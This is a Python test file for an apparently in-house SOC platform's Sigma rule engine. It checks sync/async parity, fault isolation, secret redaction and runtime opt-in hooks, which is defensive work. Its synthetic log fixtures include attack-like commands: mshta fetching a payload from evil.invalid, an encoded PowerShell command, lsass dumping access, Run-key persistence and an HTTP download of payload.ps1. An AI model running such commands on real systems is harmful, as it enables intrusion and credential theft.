"""
AutoSOC Day 38 Tests — Unified Sigma Evaluation, Sync/Async Parity, Fault Isolation & Runtime Readiness

Covers Phase 2, Week 6, Day 38 (Pranjal) objectives:
  1. Unified single/batch/protocol Sigma evaluation path with zero duplicated rule logic
  2. Sync (`evaluate_event`, `evaluate_event_outcome`, `evaluate_batch`) vs
     Async (`evaluate`, `evaluate_event_outcome_async`, `evaluate_batch_async`) parity
  3. Separation of feature extraction from rule evaluation (and extractor/features fault tolerance)
  4. Invalid rule isolation, empty/malformed/NaN event handling, secret-safe exception normalization
  5. Complete source & logsource isolation across Sysmon (1/10/11/12/13), Zeek (conn/dns/http/ssl/files),
     Suricata EVE alert, Windows Auth (4624/4625/4648), and Linux Auth (sudo/sshd)
  6. Preserved `rule_metadata` vs `explanation_data` contract, evidence redaction, Day 28 candidate conversion
  7. Controlled runtime readiness (`from_directory`, `DEFAULT_SIGMA_RULES_DIR`) + disabled-by-default & opt-in isolation
"""

import asyncio
import copy
from datetime import datetime, timezone
import inspect
import json
from pathlib import Path
import sys
from typing import Any, Dict, List
from uuid import uuid4

import pytest
from sigma.conditions import ConditionFieldEqualsValueExpression
from sigma.types import SigmaString

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.detection.contracts import DetectionCandidate  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    normalized_event_to_pipeline_dict,
    to_detection_result_dto,
)
from app.detection.schemas import DetectionResult, DetectorTypeEnum  # noqa: E402
from app.detection.sigma_engine import (  # noqa: E402
    SigmaBatchEvaluationOutcome,
    SigmaDetectionEngine,
    SigmaEventEvaluationOutcome,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    DEFAULT_SIGMA_RULES_DIR,
    LoadedSigmaRule,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.events.features import DeterministicFeatureExtractor, FeatureExtractionError  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.kafka_contract import KafkaTopic  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.protocols import (  # noqa: E402
    DetectionEngineProtocol,
    FeatureExtractorProtocol,
    NormalizedEventDetectionHookProtocol,
)
from app.events.schemas import EventFeatures  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import (  # noqa: E402
    InMemoryDetectionResultsSession,
)

_NORMALIZER = DeterministicEventNormalizer()


def _normalize(source_type: str, raw_payload: str, sensor_id: str = "sensor-day38-01") -> Dict[str, Any]:
    envelope = {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": sensor_id,
        "ingest_time": "2026-12-05T12:00:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }
    res = _NORMALIZER.normalize_envelope(envelope)
    assert res.event is not None, f"Failed to normalize {source_type}: {res.issues}"
    dumped = res.event.model_dump()
    dumped["normalization_status"] = res.normalization_status.value
    return dumped


def _envelope_dict(source_type: str, raw_payload: str, tag: str) -> Dict[str, Any]:
    return {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": f"day38-rt-{tag}",
        "ingest_time": "2026-12-05T12:00:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }


def _sysmon_xml(event_id: int, event_data_items: Dict[str, str], computer: str = "wkst-day38.corp.local") -> str:
    data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in event_data_items.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>8801</EventRecordID>"
        "<TimeCreated SystemTime='2026-12-05T11:55:00.000Z'/>"
        f"<Computer>{computer}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def _winsec_xml(event_id: int, event_data_items: Dict[str, str], computer: str = "dc01.corp.local") -> str:
    data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in event_data_items.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Security-Auditing'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>9901</EventRecordID>"
        "<Channel>Security</Channel>"
        "<TimeCreated SystemTime='2026-12-05T11:55:00.000Z'/>"
        f"<Computer>{computer}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def test_unified_sigma_evaluation_outcomes_and_fault_isolation() -> None:
    report = load_sigma_rules_from_directory(DEFAULT_SIGMA_RULES_DIR)
    assert report.issues == () and len(report.rules) >= 9

    engine = SigmaDetectionEngine(report.rules)
    assert isinstance(engine, DetectionEngineProtocol)

    async def _run() -> None:
        # 1. Empty & malformed inputs fail closed safely across all entry points
        for bad_input in (None, {}, [], "not-a-dict", {"event_id": None}, {"normalization_status": "failed"}):
            out_sync = engine.evaluate_event_outcome(bad_input)
            out_async = await engine.evaluate_event_outcome_async(bad_input)
            assert out_sync.eligible is False
            assert out_async.eligible is False
            assert out_sync.ineligible_reason is not None
            assert out_sync.ineligible_reason == out_async.ineligible_reason
            assert out_sync.results == []
            assert out_async.results == []
            assert engine.evaluate_event(bad_input) == []
            assert await engine.evaluate(bad_input, {}) == []  # type: ignore[arg-type]

        # 2. Eligible event with NO matching rules returns clean empty outcome
        benign = _normalize(
            "auth",
            "2026-12-05T11:55:00Z ssh-01 sshd[401]: Accepted publickey for alice from 10.0.0.9 port 51000 ssh2",
        )
        no_hit_sync = engine.evaluate_event_outcome(benign)
        no_hit_async = await engine.evaluate_event_outcome_async(benign)
        assert no_hit_sync.eligible is True and no_hit_async.eligible is True
        assert no_hit_sync.features_resolved is True
        assert no_hit_sync.rules_executed == len(engine.rules) == no_hit_async.rules_executed
        assert no_hit_sync.results == [] and no_hit_async.results == []
        assert no_hit_sync.rule_errors == [] and no_hit_async.rule_errors == []

        # 3. Multiple matching rules preserve deterministic rule order (WINWORD -> mshta matches BOTH T1218 & T1055)
        dual_ev = _normalize(
            "sysmon",
            _sysmon_xml(
                1,
                {
                    "Image": r"C:\Windows\System32\mshta.exe",
                    "CommandLine": "mshta.exe http://evil.invalid/payload.hta",
                    "ParentImage": r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
                },
            ),
        )
        multi_out = engine.evaluate_event_outcome(dual_ev)
        assert len(multi_out.results) == 2
        assert sorted(r.mitre_techniques[0] for r in multi_out.results) == ["T1055", "T1218"]

        # 4. Invalid rule + runtime exception in a rule must NEVER crash healthy rules or leak secrets
        healthy_rule = parse_sigma_rule_yaml(
            "title: Healthy PowerShell Rule\n"
            "id: 11111111-1111-4111-8111-111111111111\n"
            "logsource:\n  category: process_creation\n  product: windows\n"
            "detection:\n  sel:\n    Image|endswith: '\\powershell.exe'\n  condition: sel\n"
            "level: high\n"
        )

        exploding_rule_base = parse_sigma_rule_yaml(
            "title: Exploding Rule\n"
            "id: 22222222-2222-4222-8222-222222222222\n"
            "logsource:\n  category: process_creation\n  product: windows\n"
            "detection:\n  sel:\n    Image: 'x'\n  condition: sel\n"
            "level: medium\n"
        )

        class _BoomCondition(ConditionFieldEqualsValueExpression):
            def __getattribute__(self, name: str) -> Any:
                if name == "field":
                    raise RuntimeError("SuperSecretInternalToken99")
                return super().__getattribute__(name)

        boom_cond = _BoomCondition(field="host", value=SigmaString("a"))
        boom_rule = LoadedSigmaRule(
            metadata=exploding_rule_base.metadata,
            sigma_rule=exploding_rule_base.sigma_rule,
            parsed_condition=boom_cond,
        )

        faulty_engine = SigmaDetectionEngine(["not-a-valid-rule", boom_rule, healthy_rule])
        assert len(faulty_engine.rules) == 2
        assert len(faulty_engine.invalid_rule_errors) == 1

        ps_ev = _normalize(
            "sysmon",
            _sysmon_xml(
                1,
                {
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": "powershell.exe -NoP",
                },
            ),
        )
        fault_out = faulty_engine.evaluate_event_outcome(ps_ev)
        assert len(fault_out.results) == 1
        assert fault_out.results[0].detector_id == "11111111-1111-4111-8111-111111111111"
        assert len(fault_out.rule_errors) == 2
        err_blob = json.dumps([e.model_dump() for e in fault_out.rule_errors])
        assert "SuperSecretInternalToken99" not in err_blob
        assert "Invalid Sigma rule configuration" in err_blob
        assert "Sigma rule evaluation error (RuntimeError)" in err_blob

        # Same fault isolation in async protocol entry point
        async_hits = await faulty_engine.evaluate(ps_ev, {})
        assert len(async_hits) == 1
        assert async_hits[0]["detector_id"] == "11111111-1111-4111-8111-111111111111"

        # 5. Batch evaluation: skips malformed/duplicate events without halting valid ones
        dup_ps = copy.deepcopy(ps_ev)
        dup_ps["event_id"] = dup_ps["event_id"].upper()  # case variant must still dedup
        batch_sync: SigmaBatchEvaluationOutcome = faulty_engine.evaluate_batch(
            [None, {}, ps_ev, dup_ps, dual_ev]
        )
        batch_async: SigmaBatchEvaluationOutcome = await faulty_engine.evaluate_batch_async(
            [None, {}, ps_ev, dup_ps, dual_ev]
        )
        assert batch_sync.evaluated_events == 2
        assert batch_sync.skipped_ineligible_events == 3
        assert len(batch_sync.results) == 1
        assert batch_async.evaluated_events == batch_sync.evaluated_events
        assert batch_async.skipped_ineligible_events == batch_sync.skipped_ineligible_events
        assert len(batch_async.results) == len(batch_sync.results)
        assert len(batch_async.rule_errors) == len(batch_sync.rule_errors)

    asyncio.run(_run())


def test_sync_async_evaluation_parity_across_all_sources() -> None:
    report = load_sigma_rules_from_directory(DEFAULT_SIGMA_RULES_DIR)
    extractor = DeterministicFeatureExtractor()
    engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)

    events = [
        _normalize(
            "sysmon",
            _sysmon_xml(
                1,
                {
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
                },
            ),
        ),
        _normalize(
            "sysmon",
            _sysmon_xml(
                10,
                {
                    "SourceImage": r"C:\Tools\procdump64.exe",
                    "TargetImage": r"C:\Windows\System32\lsass.exe",
                    "GrantedAccess": "0x1410",
                },
            ),
        ),
        _normalize(
            "sysmon",
            _sysmon_xml(
                13,
                {
                    "EventType": "SetValue",
                    "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist",
                    "Details": r"C:\Users\Public\run.vbs",
                },
            ),
        ),
        _normalize(
            "zeek",
            json.dumps(
                {
                    "ts": 1796465640.0,
                    "uid": "ZHTTP38",
                    "log_type": "http",
                    "id.orig_h": "10.0.1.20",
                    "id.resp_h": "198.51.100.38",
                    "method": "GET",
                    "host": "bad.example.invalid",
                    "uri": "/payload.ps1",
                    "status_code": 200,
                }
            ),
        ),
        _normalize(
            "auth",
            "2026-12-05T11:55:00Z web01 sudo[101]: bob : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i",
        ),
    ]

    async def _run() -> None:
        invariant_keys = (
            "source_event_id",
            "source_event_ref",
            "detector_type",
            "detector_id",
            "detector_version",
            "severity",
            "confidence",
            "matched_indicators",
            "evidence",
            "mitre_tactics",
            "mitre_techniques",
            "explanation",
            "explanation_data",
            "rule_metadata",
            "raw_score",
            "feature_snapshot",
        )
        for ev in events:
            feats = extractor.extract_features(ev)
            sync_outcome = engine.evaluate_event_outcome(ev, features=feats)
            async_outcome = await engine.evaluate_event_outcome_async(ev, features=feats)
            sync_legacy = engine.evaluate_event(ev, features=feats)
            async_proto = await engine.evaluate(ev, feats)

            assert len(sync_outcome.results) >= 1
            assert (
                len(sync_outcome.results)
                == len(async_outcome.results)
                == len(sync_legacy)
                == len(async_proto)
            )
            for s_res, a_res, l_res, p_dict in zip(
                sync_outcome.results,
                async_outcome.results,
                sync_legacy,
                async_proto,
            ):
                s_dump = s_res.model_dump()
                a_dump = a_res.model_dump()
                l_dump = l_res.model_dump()
                for key in invariant_keys:
                    assert s_dump[key] == a_dump[key] == l_dump[key] == p_dict[key]
                assert s_dump["detection_id"] != p_dict["detection_id"]
                assert s_dump["created_at"].endswith("Z")
                assert p_dict["created_at"].endswith("Z")

                cand_sync = sigma_result_to_detection_candidate(s_res, ev)
                cand_async = sigma_result_to_detection_candidate(
                    DetectionResult(**p_dict), ev
                )
                assert cand_sync.model_dump() == cand_async.model_dump()

    asyncio.run(_run())


def test_feature_extractor_compatibility_and_separation() -> None:
    class _SpyExtractor:
        def __init__(self) -> None:
            self._inner = DeterministicFeatureExtractor()
            self.calls = 0

        def extract_features(self, normalized_event: Dict[str, Any]) -> Dict[str, Any]:
            self.calls += 1
            return self._inner.extract_features(normalized_event)

    spy = _SpyExtractor()
    assert isinstance(spy, FeatureExtractorProtocol)
    report = load_sigma_rules_from_directory(DEFAULT_SIGMA_RULES_DIR)
    engine = SigmaDetectionEngine(report.rules, feature_extractor=spy)

    dns_ev = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "uid": "ZDNS38",
                "log_type": "dns",
                "id.orig_h": "10.0.1.5",
                "id.resp_h": "8.8.8.8",
                "query": "a9f3c7d1e8b2049f6c5a3d8e7b1c2a9f.t1.c2.example.invalid",
            }
        ),
    )
    precomputed = DeterministicFeatureExtractor().extract_features(dns_ev)

    async def _run() -> None:
        # Upstream-supplied precomputed features MUST NOT invoke spy.extract_features again!
        res_sync = engine.evaluate_event(dns_ev, features=precomputed)
        res_async = await engine.evaluate(dns_ev, precomputed)
        assert len(res_sync) == 1 and len(res_async) == 1
        assert spy.calls == 0

        # Batch without precomputed features calls extract_features strictly ONCE per unique event (never twice!)
        batch = engine.evaluate_batch([dns_ev])
        assert batch.evaluated_events == 1 and len(batch.results) == 1
        assert spy.calls == 1

    asyncio.run(_run())

    # Broken precomputed features (non-dict namespace, NaN float, or forbidden key) safely fall back
    nan_feats = copy.deepcopy(precomputed)
    nan_feats["dns"]["domain_entropy"] = float("nan")
    fallback_errs: List[Any] = []
    fallback_hits = engine.evaluate_event(dns_ev, features=nan_feats, rule_errors=fallback_errs)
    assert len(fallback_hits) == 1
    assert any(e.rule_id == "feature_snapshot" for e in fallback_errs)

    # Unexpected exception from custom FeatureExtractorProtocol must not crash rule evaluation!
    class _ExplodingExtractor:
        def extract_features(self, normalized_event: Dict[str, Any]) -> Dict[str, Any]:
            raise ZeroDivisionError("internal-extractor-failure")

    ps_ev = _normalize(
        "sysmon",
        _sysmon_xml(
            1,
            {
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
            },
        ),
    )
    faulty_ext_engine = SigmaDetectionEngine(
        report.rules, feature_extractor=_ExplodingExtractor()
    )
    ext_out = faulty_ext_engine.evaluate_event_outcome(ps_ev)
    assert ext_out.eligible is True
    assert ext_out.features_resolved is False
    assert any("T1059.001" in r.mitre_techniques for r in ext_out.results)
    assert any(e.rule_id == "feature_extractor" for e in ext_out.rule_errors)

    # All 5 source families + type/timestamp/missing/NaN tolerance + deterministic repeat parity
    real_ext = DeterministicFeatureExtractor()
    base_events = [
        _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\a.exe", "TargetImage": r"C:\lsass.exe", "GrantedAccess": "0x1410"})),
        _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "Z38", "log_type": "ssl", "server_name": "tls.example.invalid"})),
        _normalize("suricata", json.dumps({"timestamp": "2026-12-05T11:55:00Z", "event_type": "alert", "host": "sur38", "alert": {"severity": 2}})),
        _normalize("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "alice", "TargetUserName": "admin", "TargetServerName": "dc01"})),
        _normalize("auth", "2026-12-05T11:55:00Z app01 sshd[12]: Failed password for invalid user bob from 198.51.100.2 port 2222 ssh2"),
    ]
    for ev in base_events:
        f1 = real_ext.extract_features(ev)
        f2 = real_ext.extract_features(ev)
        assert f1 == f2
        assert set(f1.keys()) == {"categorical", "network", "process", "file", "dns", "temporal"}
        assert "behavioral" not in f1 and "time_since_last_event_from_host" not in f1["temporal"]
        EventFeatures(**f1)

    # Aware datetime vs ISO timestamp parity; naive datetime still rejected
    dt_ev = copy.deepcopy(base_events[0])
    dt_ev["timestamp"] = datetime(2026, 12, 5, 11, 55, 0, tzinfo=timezone.utc)
    assert real_ext.extract_features(dt_ev) == real_ext.extract_features(base_events[0])
    naive_ev = copy.deepcopy(base_events[0])
    naive_ev["timestamp"] = datetime(2026, 12, 5, 11, 55, 0)
    with pytest.raises(FeatureExtractionError):
        real_ext.extract_features(naive_ev)


def test_day38_rule_matching_and_cross_source_isolation_matrix() -> None:
    report = load_sigma_rules_from_directory(DEFAULT_SIGMA_RULES_DIR)
    curated_engine = SigmaDetectionEngine(report.rules)

    # Positive & negative checks covering all 5 source families and expanded sub-formats
    s10_hit = _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\tools\dump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"}))
    s10_neg = _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Windows\System32\svchost.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"}))
    assert any("T1003.001" in r.mitre_techniques for r in curated_engine.evaluate_event(s10_hit))
    assert curated_engine.evaluate_event(s10_neg) == []

    # Sysmon EID 11 & EID 12 isolation
    s11_rule = parse_sigma_rule_yaml(
        "title: Sysmon 11 File Rule\nlogsource:\n  category: file_event\n  product: windows\n  service: sysmon\ndetection:\n  sel:\n    EventID: 11\n    TargetFilename|endswith: '.dll'\n  condition: sel\n"
    )
    s12_rule = parse_sigma_rule_yaml(
        "title: Sysmon 12 Reg Add\nlogsource:\n  category: registry_add\n  product: windows\n  service: sysmon\ndetection:\n  sel:\n    EventID: 12\n    TargetObject|contains: '\\Run'\n  condition: sel\n"
    )
    s11_ev = _normalize("sysmon", _sysmon_xml(11, {"Image": r"C:\Windows\System32\cmd.exe", "TargetFilename": r"C:\Temp\evil.dll"}))
    s12_ev = _normalize("sysmon", _sysmon_xml(12, {"EventType": "CreateKey", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\NewKey"}))
    zeek_file_dll = _normalize("zeek", json.dumps({"ts": 1796465640.0, "fuid": "FZ38", "log_type": "files", "filename": "evil.dll"}))
    assert len(SigmaDetectionEngine([s11_rule]).evaluate_event(s11_ev)) == 1
    assert SigmaDetectionEngine([s11_rule]).evaluate_event(zeek_file_dll) == []
    assert len(SigmaDetectionEngine([s12_rule]).evaluate_event(s12_ev)) == 1

    # Zeek HTTP vs SSL vs Files vs Suricata EVE alert vs Linux sudo/sshd vs Windows 4624/4625/4648
    zeek_http = _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "ZH38", "log_type": "http", "method": "POST", "host": "evil.example.invalid", "uri": "/drop.hta", "status_code": 200}))
    zeek_ssl = _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "ZS38", "log_type": "ssl", "version": "TLSv10", "cipher": "TLS_RSA_WITH_RC4_128_SHA", "server_name": "evil.example.invalid", "resumed": False}))
    zeek_conn = _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "ZC38", "log_type": "conn", "id.orig_h": "10.0.1.5", "id.resp_h": "93.184.216.34", "id.resp_p": 443, "proto": "tcp"}))
    sur_alert = _normalize("suricata", json.dumps({"timestamp": "2026-12-05T11:55:00Z", "event_type": "alert", "host": "ids-38", "src_ip": "10.0.1.5", "dest_ip": "198.51.100.88", "alert": {"severity": 1, "signature_id": 2031001, "signature": "ET MALWARE Test", "category": "Trojan"}}))
    win_4624 = _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "LogonType": "10", "IpAddress": "198.51.100.8"}))
    win_4625 = _normalize("windows_event_log", _winsec_xml(4625, {"TargetUserName": "admin", "Status": "0xc000006d", "IpAddress": "198.51.100.8"}))
    win_4648 = _normalize("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "alice", "TargetUserName": "DomainAdmin", "TargetServerName": "dc01.corp.local", "ProcessName": r"C:\Tools\runas.exe"}))
    lin_sudo = _normalize("auth", "2026-12-05T11:55:00Z app38 sudo[300]: bob : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh")
    lin_sshd = _normalize("auth", "2026-12-05T11:55:00Z app38 sshd[301]: Failed password for invalid user root from 198.51.100.8 port 2222 ssh2")

    ssl_rule = parse_sigma_rule_yaml("title: SSL Check\nlogsource:\n  product: zeek\n  service: ssl\ndetection:\n  sel:\n    cipher|contains: 'RC4'\n  condition: sel\n")
    files_rule = parse_sigma_rule_yaml("title: Files Check\nlogsource:\n  product: zeek\n  service: files\ndetection:\n  sel:\n    filename|endswith: '.dll'\n  condition: sel\n")
    sur_kw_rule = parse_sigma_rule_yaml("title: Suricata Keyword Check\nlogsource:\n  product: suricata\n  service: alert\ndetection:\n  keywords:\n    - 'ET MALWARE Test'\n  condition: keywords\n")
    w4624_rule = parse_sigma_rule_yaml("title: Win 4624\nlogsource:\n  product: windows\n  service: security\ndetection:\n  sel:\n    EventID: 4624\n    LogonType: 10\n  condition: sel\n")
    w4625_rule = parse_sigma_rule_yaml("title: Win 4625\nlogsource:\n  product: windows\n  service: security\ndetection:\n  sel:\n    EventID: 4625\n    Status: '0xc000006d'\n  condition: sel\n")
    w4648_rule = parse_sigma_rule_yaml("title: Win 4648\nlogsource:\n  product: windows\n  service: security\ndetection:\n  sel:\n    EventID: 4648\n    SubjectUserName: 'alice'\n    ProcessName|endswith: '\\runas.exe'\n  condition: sel\n")
    sshd_rule = parse_sigma_rule_yaml("title: SSHD Rule\nlogsource:\n  product: linux\n  service: sshd\ndetection:\n  sel:\n    invalid_user: true\n    auth_method: 'password'\n  condition: sel\n")

    assert any("T1071.001" in r.mitre_techniques for r in curated_engine.evaluate_event(zeek_http))
    assert any("T1548.003" in r.mitre_techniques for r in curated_engine.evaluate_event(lin_sudo))
    assert len(SigmaDetectionEngine([ssl_rule]).evaluate_event(zeek_ssl)) == 1
    assert SigmaDetectionEngine([ssl_rule]).evaluate_event(zeek_conn) == []
    assert len(SigmaDetectionEngine([files_rule]).evaluate_event(zeek_file_dll)) == 1
    assert SigmaDetectionEngine([files_rule]).evaluate_event(s11_ev) == []
    assert len(SigmaDetectionEngine([sur_kw_rule]).evaluate_event(sur_alert)) == 1
    assert SigmaDetectionEngine([sur_kw_rule]).evaluate_event(zeek_http) == []
    assert len(SigmaDetectionEngine([w4624_rule]).evaluate_event(win_4624)) == 1
    assert len(SigmaDetectionEngine([w4625_rule]).evaluate_event(win_4625)) == 1
    assert len(SigmaDetectionEngine([w4648_rule]).evaluate_event(win_4648)) == 1
    assert SigmaDetectionEngine([w4625_rule]).evaluate_event(lin_sshd) == []
    assert len(SigmaDetectionEngine([sshd_rule]).evaluate_event(lin_sshd)) == 1
    assert SigmaDetectionEngine([sshd_rule]).evaluate_event(lin_sudo) == []
    assert SigmaDetectionEngine([sshd_rule]).evaluate_event(win_4625) == []


def test_metadata_evidence_redaction_and_candidate_contract() -> None:
    report = load_sigma_rules_from_directory(DEFAULT_SIGMA_RULES_DIR)
    engine = SigmaDetectionEngine(report.rules)

    zeek_secret_dns = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "uid": "ZSEC38",
                "log_type": "dns",
                "id.orig_h": "10.0.1.9",
                "id.resp_h": "8.8.8.8",
                "query": "a9f3c7d1e8b2049f6c5a3d8e7b1c2a9f.t1.c2.example.invalid",
                "answers": ["http://admin:SuperDnsSecret38@evil.example/c2?token=Tok38"],
            }
        ),
    )
    ans_rule = parse_sigma_rule_yaml(
        "title: DNS Answer Contains Secret URL\n"
        "logsource:\n  product: zeek\n  service: dns\n"
        "detection:\n  sel:\n    answers|contains: 'evil.example'\n  condition: sel\n"
        "level: medium\n"
    )
    ans_engine = SigmaDetectionEngine([ans_rule])
    hits = ans_engine.evaluate_event(zeek_secret_dns)
    assert len(hits) == 1
    res = hits[0]
    dumped_str = json.dumps(res.model_dump())
    assert "SuperDnsSecret38" not in dumped_str
    assert "Tok38" not in dumped_str

    # Verify strict rule_metadata vs explanation_data contract
    assert res.rule_metadata is not None
    assert {"title", "rule_id", "rule_version", "rule_hash", "status", "level", "logsource"}.issubset(
        res.rule_metadata.keys()
    )
    assert res.explanation_data == {
        "rule_title": res.rule_metadata["title"],
        "matched_fields": [item.field for item in res.evidence],
        "indicator_count": len(res.matched_indicators),
    }
    for catalog_only in ("rule_hash", "logsource", "tags", "status", "level"):
        assert catalog_only not in res.explanation_data

    # Candidate backward compatibility
    cand: DetectionCandidate = sigma_result_to_detection_candidate(res, zeek_secret_dns)
    assert cand.rule_name == res.rule_metadata["title"]
    assert engine.evaluate_event(zeek_secret_dns)[0].rule_metadata is not None


def test_controlled_runtime_readiness_disabled_by_default_and_opt_in_isolation() -> None:
    # 1. Verify disabled-by-default runtime boundaries across HTTP & Kafka ingestion
    assert inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default is None
    assert inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default is None
    assert kafka_ingestion_bridge._detection_hook is None
    noop_hook = DetectionResultPipelineService()
    assert isinstance(noop_hook, NormalizedEventDetectionHookProtocol)

    # 2. Read-only factory loads cleanly and degrades gracefully on missing directory
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) >= 9
    empty_engine, missing_report = SigmaDetectionEngine.from_directory(
        BACKEND_ROOT / "app" / "detection" / "nonexistent_sigma_dir_day38"
    )
    assert len(empty_engine.rules) == 0
    assert missing_report.issues and missing_report.issues[0].error_type == "directory_missing"

    # 3. Opt-in HTTP + Kafka bridge execution and fault-isolation boundary
    extractor = DeterministicFeatureExtractor()
    opt_in_hook = DetectionResultPipelineService(feature_extractor=extractor, detector=engine)

    class _ExplodingHook:
        async def process_normalized_event(self, session: Any, normalized_event: Any) -> Dict[str, Any]:
            raise RuntimeError("HookCrashMustNotBreakIngestion")

    async def _run() -> None:
        sess = InMemoryDetectionResultsSession()
        redis_svc = RedisService()
        ing_svc = IngestionService(dedup_cache=redis_svc)
        norm_svc = NormalizationService()

        def _sudo_line(pid: int) -> str:
            return (
                f"2026-12-05T06:00:00Z app38 sudo[{pid}]: bob : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i"
            )

        # Without hook -> zero detection results created (disabled-by-default HTTP path)
        resp_disabled = await ing_svc.ingest_envelope(
            sess, _envelope_dict("auth", _sudo_line(701), "disabled"), normalization_service=norm_svc
        )
        assert resp_disabled.normalization_status in ("normalized", "normalized_with_warnings")
        assert len(sess.detection_result_rows) == 0

        # With explicit opt-in hook -> persists canonical DetectionResult with rule_metadata
        resp_enabled = await ing_svc.ingest_envelope(
            sess,
            _envelope_dict("auth", _sudo_line(702), "optin"),
            normalization_service=norm_svc,
            detection_hook=opt_in_hook,
        )
        assert resp_enabled.normalization_status in ("normalized", "normalized_with_warnings")
        assert len(sess.detection_result_rows) == 1
        dto = to_detection_result_dto(sess.detection_result_rows[0])
        assert dto.rule_metadata and dto.rule_metadata["rule_id"] == dto.detector_id

        # Failing opt-in hook inside HTTP ingestion & Kafka bridge does not fail raw/norm persistence or Kafka commit
        resp_fault = await ing_svc.ingest_envelope(
            sess,
            _envelope_dict("auth", _sudo_line(703), "fault"),
            normalization_service=norm_svc,
            detection_hook=_ExplodingHook(),  # type: ignore[arg-type]
        )
        assert resp_fault.normalization_status in ("normalized", "normalized_with_warnings")

        producer = RecordingKafkaProducer()
        consumer = FakeKafkaConsumer()

        class _SessCtx:
            async def __aenter__(self) -> InMemoryDetectionResultsSession:
                return sess

            async def __aexit__(self, exc_type, exc, tb) -> bool:
                return False

        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: producer),
            ingestion_service=IngestionService(dedup_cache=redis_svc),
            normalization_service=norm_svc,
            detection_hook=_ExplodingHook(),  # type: ignore[arg-type]
            session_factory=lambda: _SessCtx(),  # type: ignore[arg-type]
        )
        kafka_out = await bridge.process_message(
            FakeKafkaMessage(
                topic=KafkaTopic.RAW_AUTH.value,
                value=json.dumps(_envelope_dict("auth", _sudo_line(704), "kafka-fault")).encode("utf-8"),
            ),
            consumer=consumer,
        )
        assert kafka_out.outcome == "persisted" and kafka_out.committed is True

    asyncio.run(_run())
